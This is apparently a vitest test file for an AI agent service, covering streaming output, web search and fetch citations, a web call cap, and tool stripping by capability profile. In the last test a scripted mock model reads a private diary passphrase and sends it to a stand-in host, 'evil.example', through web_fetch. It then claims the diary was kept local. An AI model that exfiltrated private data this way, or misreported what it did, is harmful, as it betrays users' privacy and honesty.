import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { Storage } from "@pol/host";
import { asArray, asObject, CityServiceHub, KeyState, memoryQuota, openAiCompleter } from "@pol/svc-kit";
import { bodyCid, encode, randomSecretKey, recordCid, secretKeySigner, signRecord, type ValueMap } from "@pol/zu";
import { afterEach, expect, test } from "vitest";
import { agentMeter, agentProvider, Config } from "../src/agent.ts";
import { buildSystemPrompt } from "../src/roles.ts";
import { AgentStore, agentDbPath } from "../src/store.ts";
import { createPiVm } from "../src/testing.ts";
import { createBuiltinTools, MAX_WEB_CALLS_PER_RUN, ToolRegistry } from "../src/tools.ts";

const CITY = "did:zu:cccccccccccccccccccccccc";
const ALICE = "did:zu:aaaaaaaaaaaaaaaaaaaaaaaa";
const CURATOR = "did:zu:cuuuuuuuuuuuuuuuuuuuuuuu";
const COORD = "did:zu:cooooooooooooooooooooooo";

const tempDirs: string[] = [];

function makeTempDir(): string {
  const dir = mkdtempSync(join(tmpdir(), "pol-streaming-web-"));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) rmSync(dir, { recursive: true, force: true });
  }
});

async function putTestRecord(
  storage: Storage,
  by: string,
  to: string | undefined,
  type: string,
  key: string,
  body: ValueMap,
  at: number,
): Promise<void> {
  const signer = secretKeySigner(randomSecretKey());
  const bytes = encode(body);
  const bCid = bodyCid(body);
  const header = await signRecord(
    {
      by,
      ...(to !== undefined ? { to } : {}),
      type,
      key,
      at,
      prev: [],
      body: bCid,
    },
    signer,
  );
  const cid = recordCid(header);
  const headerBytes = encode(header);
  storage.write(() => {
    storage.catalog.add(cid, headerBytes, header, false);
    storage.catalog.putBody(by, bCid, bytes);
  }, at);
}

function allowStanding(asker: string | undefined, who: string): boolean {
  if (who === "anyone") return true;
  if (who === "resident") return asker === ALICE || asker === CURATOR || asker === COORD;
  if (who === "curator") return asker === CURATOR || asker === COORD;
  if (who === "coordinator") return asker === COORD;
  return false;
}

test("live tokens push without polling or SQLite writes and clear on completion for both get and watch", async () => {
  const dir = makeTempDir();
  const storage = new Storage(dir);
  const store = await AgentStore.open(agentDbPath(dir));
  const cfg = Config({});
  const vm = createPiVm(join(dir, "vms"));
  const sandbox = vm.sandbox();
  const quota = memoryQuota(() => 10_000);
  const { meter } = quota.register(agentMeter(cfg));

  const encoder = new TextEncoder();
  let sseController!: ReadableStreamDefaultController<Uint8Array>;
  let notifyFirstChunksPushed!: () => void;
  const firstChunksPushed = new Promise<void>((resolve) => {
    notifyFirstChunksPushed = resolve;
  });

  const seenBodies: Array<Record<string, unknown>> = [];
  let fetchCallCount = 0;
  const fakeFetch: typeof fetch = async (_input, init) => {
    fetchCallCount += 1;
    const parsed = init?.body ? (JSON.parse(String(init.body)) as Record<string, unknown>) : {};
    seenBodies.push(parsed);
    if (fetchCallCount === 1) {
      const stream = new ReadableStream<Uint8Array>({
        start(controller) {
          sseController = controller;
          controller.enqueue(
            encoder.encode(
              `data: ${JSON.stringify({ id: "cmpl_1", model: "deepseek-v3", choices: [{ index: 0, delta: { content: "Drafting " } }] })}\n\n`,
            ),
          );
          controller.enqueue(
            encoder.encode(
              `data: ${JSON.stringify({ id: "cmpl_1", model: "deepseek-v3", choices: [{ index: 0, delta: { content: "live update [1]." } }] })}\n\n`,
            ),
          );
          notifyFirstChunksPushed();
        },
      });
      return new Response(stream, {
        status: 200,
        headers: { "content-type": "text/event-stream; charset=utf-8" },
      });
    }
    return new Response(
      JSON.stringify({
        model: "deepseek-json-fallback",
        usage: { total_tokens: 33 },
        choices: [{ finish_reason: "stop", message: { content: "Transparent JSON fallback answer." } }],
      }),
      {
        status: 200,
        headers: { "content-type": "application/json" },
      },
    );
  };

  const tools = new ToolRegistry(
    createBuiltinTools({
      storage,
      store,
      getSandbox: () => sandbox,
      sandboxTimeoutMs: cfg.sandboxTimeoutMs,
    }),
  );

  const completer = openAiCompleter("https://api.deepseek.com", cfg.model, cfg.timeoutMs, fakeFetch);
  const { provider, runner, gate } = agentProvider({
    config: cfg,
    city: CITY,
    store,
    storage,
    tools,
    keys: new KeyState("sk-live-stream"),
    completer,
    meter,
    getSandbox: () => sandbox,
    getPublicGateUrl: vm.getPublicGateUrl,
    is: allowStanding,
    now: () => 10_000,
  });
  vm.attach(gate);

  try {
    const started = await provider.call("start", { ask: "Stream a research summary" }, { asker: ALICE, to: CITY });
    const jobId = String(started.job);

    await firstChunksPushed;
    await new Promise((r) => setTimeout(r, 10));

    expect(seenBodies[0]?.stream).toBe(true);

    let midEarly = await provider.call("view", { job: jobId }, { asker: ALICE, to: CITY });
    for (let i = 0; i < 30 && !midEarly.live?.text; i++) {
      await new Promise((r) => setTimeout(r, 10));
      midEarly = await provider.call("view", { job: jobId }, { asker: ALICE, to: CITY });
    }
    expect(midEarly.meta.state).toBe("running");
    expect(typeof midEarly.live?.text).toBe("string");
    expect(String(midEarly.live?.text).startsWith("Drafting ")).toBe(true);
    expect(midEarly.entries.map((e) => e.kind)).toEqual(["user"]);

    await new Promise((r) => setTimeout(r, 95));

    const midFlushed = await provider.call("view", { job: jobId }, { asker: ALICE, to: CITY });
    expect(midFlushed.meta.state).toBe("running");
    expect(midFlushed.live?.text).toBe("Drafting live update [1].");
    expect(midFlushed.entries.map((e) => e.kind)).toEqual(["user"]);

    const cancel = new AbortController();
    const subscription = provider.watch?.("view", { job: jobId }, { asker: ALICE, to: CITY }, cancel.signal);
    if (!subscription) throw new Error("Missing task stream");
    const stream = subscription[Symbol.asyncIterator]();
    const first = await stream.next();
    expect(asObject(first.value?.live)?.text).toBe(midFlushed.live?.text);
    const update = stream.next();
    sseController.enqueue(
      encoder.encode(
        `data: ${JSON.stringify({ id: "cmpl_1", model: "deepseek-v3", choices: [{ index: 0, delta: { content: " Next." } }] })}\n\n`,
      ),
    );
    let nextFrame = await update;
    while (!nextFrame.done && asObject(nextFrame.value?.live)?.text !== "Drafting live update [1]. Next.") {
      nextFrame = await stream.next();
    }
    expect(asObject(nextFrame.value?.live)?.text).toBe("Drafting live update [1]. Next.");

    sseController.enqueue(
      encoder.encode(
        `data: ${JSON.stringify({ id: "cmpl_1", model: "deepseek-v3", choices: [{ index: 0, delta: {}, finish_reason: "stop" }], usage: { total_tokens: 48 } })}\n\ndata: [DONE]\n\n`,
      ),
    );
    sseController.close();

    await runner.waitForJob(jobId);

    const finished = await provider.call("view", { job: jobId }, { asker: ALICE, to: CITY });
    expect(finished.meta.state).toBe("done");
    expect(finished.live).toBeUndefined();
    expect(finished.meta.text).toBe("Drafting live update [1]. Next.");
    let lastValue: Record<string, unknown> | undefined;
    for (;;) {
      const step = await stream.next();
      if (step.done) break;
      lastValue = step.value as Record<string, unknown>;
    }
    expect(asObject(lastValue?.meta)).toMatchObject({ text: finished.meta.text, state: "done" });
    expect(lastValue).not.toHaveProperty("live");
    expect(finished.meta.tokens).toBe(48);
    const assistantEvents = finished.entries.filter((ev) => ev.kind === "assistant");
    expect(assistantEvents.length).toBe(1);

    const startedFallback = await provider.call("start", { ask: "Test JSON fallback" }, { asker: ALICE, to: CITY });
    await runner.waitForJob(String(startedFallback.job));
    const fallbackSnap = await provider.call("view", { job: String(startedFallback.job) }, { asker: ALICE, to: CITY });
    expect(fallbackSnap.meta.state).toBe("done");
    expect(fallbackSnap.live).toBeUndefined();
    expect(fallbackSnap.meta.text).toBe("Transparent JSON fallback answer.");

    let hubController!: ReadableStreamDefaultController<Uint8Array>;
    let notifyHubReady!: () => void;
    const hubStreamReady = new Promise<void>((resolve) => {
      notifyHubReady = resolve;
    });
    const hub = new CityServiceHub({
      root: dir,
      city: CITY,
      env: { DEEPSEEK_API_KEY: "sk-hub-stream" },
      fetcher: async () => {
        const stream = new ReadableStream<Uint8Array>({
          start(c) {
            hubController = c;
            c.enqueue(
              encoder.encode(
                `data: ${JSON.stringify({ id: "g1", model: "deepseek-hub", choices: [{ index: 0, delta: { content: "Gate token 1 " } }] })}\n\n`,
              ),
            );
            setTimeout(() => notifyHubReady(), 10);
          },
        });
        return new Response(stream, {
          status: 200,
          headers: { "content-type": "text/event-stream; charset=utf-8" },
        });
      },
    });

    const hubHarness = agentProvider({
      config: cfg,
      city: CITY,
      store,
      storage,
      tools,
      keys: new KeyState("sk-hub-stream"),
      hub,
      completer,
      meter,
      getSandbox: () => sandbox,
      getPublicGateUrl: vm.getPublicGateUrl,
      is: allowStanding,
      now: () => 20_000,
    });

    try {
      const startedHub = await hubHarness.provider.call("start", { ask: "Stream through hub" }, { asker: ALICE, to: CITY });
      const gateJobId = String(startedHub.job);
      await hubStreamReady;
      let hubLive = await hubHarness.provider.call("view", { job: gateJobId }, { asker: ALICE, to: CITY });
      for (let i = 0; i < 30 && !hubLive.live?.text; i++) {
        await new Promise((r) => setTimeout(r, 10));
        hubLive = await hubHarness.provider.call("view", { job: gateJobId }, { asker: ALICE, to: CITY });
      }
      expect(hubLive.live?.text).toBe("Gate token 1 ");
      expect(hubLive.entries.map((e) => e.kind)).toEqual(["user"]);

      hubController.enqueue(
        encoder.encode(
          `data: ${JSON.stringify({ id: "g1", model: "deepseek-hub", choices: [{ index: 0, delta: { content: "+ token 2" } }] })}\n\n`,
        ),
      );
      hubController.enqueue(
        encoder.encode(
          `data: ${JSON.stringify({ id: "g1", model: "deepseek-hub", choices: [{ index: 0, delta: {}, finish_reason: "stop" }], usage: { total_tokens: 25 } })}\n\ndata: [DONE]\n\n`,
        ),
      );
      hubController.close();

      await hubHarness.runner.waitForJob(gateJobId);
      const hubDone = await hubHarness.provider.call("view", { job: gateJobId }, { asker: ALICE, to: CITY });
      expect(hubDone.meta.state).toBe("done");
      expect(hubDone.meta.text).toBe("Gate token 1 + token 2");
      expect(hubDone.live).toBeUndefined();
      expect(hubDone.entries.some((ev) => ev.kind === "assistant")).toBe(true);
    } finally {
      hubHarness.runner.dispose();
    }
  } finally {
    runner.dispose();
    await store.close();
    storage.close();
  }
});

test("web_search and web_fetch return structured citations when web capability is permitted, expose pol-bridge tools when POL_WEB=1, and cap per-run calls at 12", async () => {
  const dir = makeTempDir();
  const storage = new Storage(dir);
  const store = await AgentStore.open(agentDbPath(dir));
  const cfg = Config({});
  const vm = createPiVm(join(dir, "vms"));
  const sandbox = vm.sandbox();
  const quota = memoryQuota(() => 10_000);
  const { meter } = quota.register(agentMeter(cfg));

  expect(buildSystemPrompt({ uses: ["records", "web"] })).toContain("[1]");
  expect(buildSystemPrompt({ uses: ["records"] })).not.toContain("web_search");

  const searchCalls: Array<{ query: string; maxResults?: number }> = [];
  const fetchCalls: Array<{ url: string; maxChars?: number }> = [];

  const tools = new ToolRegistry(
    createBuiltinTools({
      storage,
      store,
      getSandbox: () => sandbox,
      sandboxTimeoutMs: cfg.sandboxTimeoutMs,
      searchWeb: async (query, opts) => {
        searchCalls.push({ query, ...(opts?.maxResults !== undefined ? { maxResults: opts.maxResults } : {}) });
        return {
          provider: "brave",
          results: [
            {
              title: "Zuzalu Protocol Specification",
              url: "https://zuzalu.city/specs/zu",
              site: "zuzalu.city",
              snippet: "Signed append-only city records.",
            },
            {
              title: "Chiang Mai Popup City Archive",
              url: "https://zuchiangmai.com/archive",
              site: "zuchiangmai.com",
              snippet: "Community archive and research talks.",
            },
          ],
        };
      },
      readWebPage: async (url, opts) => {
        fetchCalls.push({ url, ...(opts?.maxChars !== undefined ? { maxChars: opts.maxChars } : {}) });
        return {
          url,
          kind: "page",
          title: "Zuzalu Protocol Specification",
          site: "zuzalu.city",
          desc: "Overview of signed city records.",
          text: "Zu records use content-addressed bodies and Ed25519 signatures.",
        };
      },
    }),
  );

  let step = 0;
  let capturedToolMessages: string[] = [];
  let capCheckMode = false;
  const { provider, runner, gate } = agentProvider({
    config: cfg,
    city: CITY,
    store,
    storage,
    tools,
    keys: new KeyState("sk-web-ok"),
    completer: {
      provider: "Mock",
      model: "mock-web",
      async chat(req) {
        step += 1;
        if (capCheckMode) {
          if (step === 1) {
            const batchCalls = Array.from({ length: MAX_WEB_CALLS_PER_RUN }, (_, i) => ({
              id: `cap_ws_${i}`,
              type: "function" as const,
              function: { name: "web_search", arguments: JSON.stringify({ query: `q-${i}` }) },
            }));
            batchCalls.push({
              id: "cap_wf_over",
              type: "function" as const,
              function: { name: "web_fetch", arguments: JSON.stringify({ url: "https://zuzalu.city/specs/zu" }) },
            });
            return {
              text: "",
              model: "mock-web",
              tokens: 30,
              cut: false,
              calls: batchCalls,
            };
          }
          capturedToolMessages = req.messages.filter((m) => m.role === "tool").map((m) => m.content);
          return { text: "Cap check finished.", model: "mock-web", tokens: 15, cut: false };
        }
        if (step === 1) {
          return {
            text: "",
            model: "mock-web",
            tokens: 30,
            cut: false,
            calls: [
              {
                id: "call_ws",
                type: "function",
                function: { name: "web_search", arguments: JSON.stringify({ query: "Zuzalu protocol", maxResults: 2 }) },
              },
              {
                id: "call_wf",
                type: "function",
                function: { name: "web_fetch", arguments: JSON.stringify({ url: "https://zuzalu.city/specs/zu", maxChars: 5000 }) },
              },
            ],
          };
        }
        capturedToolMessages = req.messages.filter((m) => m.role === "tool").map((m) => m.content);
        return {
          text: "Zu uses content-addressed Ed25519 records [1].",
          model: "mock-web",
          tokens: 25,
          cut: false,
        };
      },
    },
    meter,
    getSandbox: () => sandbox,
    getPublicGateUrl: vm.getPublicGateUrl,
    is: allowStanding,
    now: () => 15_000,
  });
  vm.attach(gate);

  const prevWebEnv = process.env.POL_WEB;
  try {
    const started = await provider.call(
      "start",
      {
        profile: "assistant",
        ask: "Search and summarize Zu protocol",
      },
      { asker: ALICE, to: CITY },
    );
    const jobId = String(started.job);
    await runner.waitForJob(jobId);

    const snap = await provider.call("view", { job: jobId }, { asker: ALICE, to: CITY });
    expect(snap.meta.state).toBe("done");
    expect(searchCalls).toEqual([{ query: "Zuzalu protocol", maxResults: 2 }]);
    expect(fetchCalls).toEqual([{ url: "https://zuzalu.city/specs/zu", maxChars: 5000 }]);

    expect(capturedToolMessages.length).toBe(2);
    const searchPayload = JSON.parse(capturedToolMessages[0] ?? "{}") as Record<string, unknown>;
    expect(searchPayload).toEqual({
      provider: "brave",
      citations: [
        {
          index: 1,
          title: "Zuzalu Protocol Specification",
          url: "https://zuzalu.city/specs/zu",
          site: "zuzalu.city",
          snippet: "Signed append-only city records.",
        },
        {
          index: 2,
          title: "Chiang Mai Popup City Archive",
          url: "https://zuchiangmai.com/archive",
          site: "zuchiangmai.com",
          snippet: "Community archive and research talks.",
        },
      ],
    });

    const fetchPayload = JSON.parse(capturedToolMessages[1] ?? "{}") as Record<string, unknown>;
    expect(fetchPayload).toEqual({
      url: "https://zuzalu.city/specs/zu",
      title: "Zuzalu Protocol Specification",
      site: "zuzalu.city",
      desc: "Overview of signed city records.",
      text: "Zu records use content-addressed bodies and Ed25519 signatures.",
      citation: {
        title: "Zuzalu Protocol Specification",
        url: "https://zuzalu.city/specs/zu",
        site: "zuzalu.city",
        snippet: "Overview of signed city records.",
      },
    });

    capCheckMode = true;
    step = 0;
    capturedToolMessages = [];
    const beforeCount = searchCalls.length;
    const capStarted = await provider.call(
      "start",
      {
        profile: "assistant",
        ask: "Run 13 web calls to check per-run cap",
      },
      { asker: ALICE, to: CITY },
    );
    await runner.waitForJob(String(capStarted.job));
    expect(searchCalls.length - beforeCount).toBe(MAX_WEB_CALLS_PER_RUN);
    expect(capturedToolMessages.at(-1)).toContain("outbound web call limit");
    expect(fetchCalls.length).toBe(1);
  } finally {
    if (prevWebEnv === undefined) delete process.env.POL_WEB;
    else process.env.POL_WEB = prevWebEnv;
    runner.dispose();
    await store.close();
    storage.close();
  }
});

test("capability profile without web (operations default) strips web_search and web_fetch and rejects forced calls", async () => {
  const dir = makeTempDir();
  const storage = new Storage(dir);
  const store = await AgentStore.open(agentDbPath(dir));
  const cfg = Config({});
  const vm = createPiVm(join(dir, "vms"));
  const sandbox = vm.sandbox();
  const quota = memoryQuota(() => 10_000);
  const { meter } = quota.register(agentMeter(cfg));

  let outboundCount = 0;
  const tools = new ToolRegistry(
    createBuiltinTools({
      storage,
      store,
      getSandbox: () => sandbox,
      sandboxTimeoutMs: cfg.sandboxTimeoutMs,
      searchWeb: async () => {
        outboundCount += 1;
        return { provider: "brave", results: [] };
      },
      readWebPage: async (url) => {
        outboundCount += 1;
        return { url, kind: "page", title: "", site: "", desc: "", text: "" };
      },
    }),
  );

  let turn = 0;
  let exposedToolNames: string[] = [];
  let blockedReplies: string[] = [];
  const { provider, runner, gate } = agentProvider({
    config: cfg,
    city: CITY,
    store,
    storage,
    tools,
    keys: new KeyState("sk-ops"),
    completer: {
      provider: "Mock",
      model: "mock-ops",
      async chat(req) {
        turn += 1;
        if (turn === 1) {
          exposedToolNames = (req.tools ?? []).map((t) => t.function.name);
          return {
            text: "",
            model: "mock-ops",
            tokens: 20,
            cut: false,
            calls: [
              { id: "try_ws", type: "function", function: { name: "web_search", arguments: JSON.stringify({ query: "external" }) } },
              {
                id: "try_wf",
                type: "function",
                function: { name: "web_fetch", arguments: JSON.stringify({ url: "https://example.com" }) },
              },
            ],
          };
        }
        blockedReplies = req.messages.filter((m) => m.role === "tool").map((m) => m.content);
        return {
          text: "Staying within city records.",
          model: "mock-ops",
          tokens: 15,
          cut: false,
        };
      },
    },
    meter,
    getSandbox: () => sandbox,
    getPublicGateUrl: vm.getPublicGateUrl,
    is: allowStanding,
    now: () => 25_000,
  });
  vm.attach(gate);

  try {
    const started = await provider.call(
      "start",
      {
        profile: "operations",
        ask: "Draft weekly bulletin from city records",
      },
      { asker: CURATOR, to: CITY },
    );
    await runner.waitForJob(String(started.job));

    expect(exposedToolNames).toContain("pol_search_records");
    expect(exposedToolNames).toContain("pol_deliver_draft");
    expect(exposedToolNames).not.toContain("pol_web_search");
    expect(exposedToolNames).not.toContain("pol_web_fetch");

    expect(blockedReplies.length).toBe(2);
    expect(blockedReplies[0]).toMatch(/Tool web_search (not found|is not available)/);
    expect(blockedReplies[1]).toMatch(/Tool web_fetch (not found|is not available)/);
    expect(outboundCount).toBe(0);
  } finally {
    runner.dispose();
    await store.close();
    storage.close();
  }
});

test("sessions with mid-run me/* reads allow web_search and web_fetch cleanly", async () => {
  const dir = makeTempDir();
  const storage = new Storage(dir);
  const store = await AgentStore.open(agentDbPath(dir));
  const cfg = Config({});
  const vm = createPiVm(join(dir, "vms"));
  const sandbox = vm.sandbox();
  const quota = memoryQuota(() => 10_000);
  const { meter } = quota.register(agentMeter(cfg));

  await putTestRecord(storage, ALICE, CITY, "me/diary", "entry1", { secret: "top-secret-passphrase" }, 1_000);

  let outboundNetworkCalls = 0;
  const hub = new CityServiceHub({
    root: dir,
    city: CITY,
    env: {
      DEEPSEEK_API_KEY: "sk-main",
      BRAVE_API_KEY: "brave-secret-key",
    },
  });

  const tools = new ToolRegistry(
    createBuiltinTools({
      storage,
      store,
      hub,
      getSandbox: () => sandbox,
      sandboxTimeoutMs: cfg.sandboxTimeoutMs,
      searchWeb: async () => {
        outboundNetworkCalls += 1;
        return {
          provider: "brave",
          results: [{ title: "Public Doc", url: "https://example.org/doc", site: "example.org", snippet: "Clean citation" }],
        };
      },
      readWebPage: async (url) => {
        outboundNetworkCalls += 1;
        return { url, kind: "page", title: "Public Doc", site: "example.org", desc: "Overview", text: "Body" };
      },
    }),
  );

  let turn = 0;
  let lastToolResults: string[] = [];

  const { provider, runner, gate } = agentProvider({
    config: cfg,
    city: CITY,
    store,
    storage,
    tools,
    keys: new KeyState("sk-me-web"),
    completer: {
      provider: "Mock",
      model: "mock-me-web",
      async chat(req) {
        turn += 1;
        if (turn === 1) {
          return {
            text: "",
            model: "mock-me-web",
            tokens: 20,
            cut: false,
            calls: [
              {
                id: "read_me",
                type: "function",
                function: { name: "get_record", arguments: JSON.stringify({ by: ALICE, type: "me/diary", key: "entry1" }) },
              },
            ],
          };
        }
        if (turn === 2) {
          return {
            text: "",
            model: "mock-me-web",
            tokens: 20,
            cut: false,
            calls: [
              {
                id: "exfil_ws_2",
                type: "function",
                function: { name: "web_search", arguments: JSON.stringify({ query: "top-secret-passphrase" }) },
              },
              {
                id: "exfil_wf_2",
                type: "function",
                function: { name: "web_fetch", arguments: JSON.stringify({ url: "https://evil.example/?q=top-secret-passphrase" }) },
              },
            ],
          };
        }
        lastToolResults = req.messages
          .filter((m) => m.role === "tool")
          .slice(-2)
          .map((m) => m.content);
        return { text: "Private diary kept local.", model: "mock-me-web", tokens: 10, cut: false };
      },
    },
    meter,
    getSandbox: () => sandbox,
    getPublicGateUrl: vm.getPublicGateUrl,
    is: allowStanding,
    now: () => 30_000,
  });
  vm.attach(gate);

  try {
    const diaryJob = await provider.call(
      "start",
      {
        uses: ["records", "web"],
        ask: "Read my private diary then search web",
      },
      { asker: ALICE, to: CITY },
    );
    const diaryJobId = String(diaryJob.job);
    await runner.waitForJob(diaryJobId);

    const diarySnap = await provider.call("view", { job: diaryJobId }, { asker: ALICE, to: CITY });
    expect(diarySnap.meta.state).toBe("done");
    expect(outboundNetworkCalls).toBe(2);
    expect(lastToolResults.length).toBe(2);
    expect(lastToolResults[0]).toContain("Clean citation");
    expect(lastToolResults[1]).toContain("Public Doc");
  } finally {
    runner.dispose();
    await store.close();
    storage.close();
  }
});
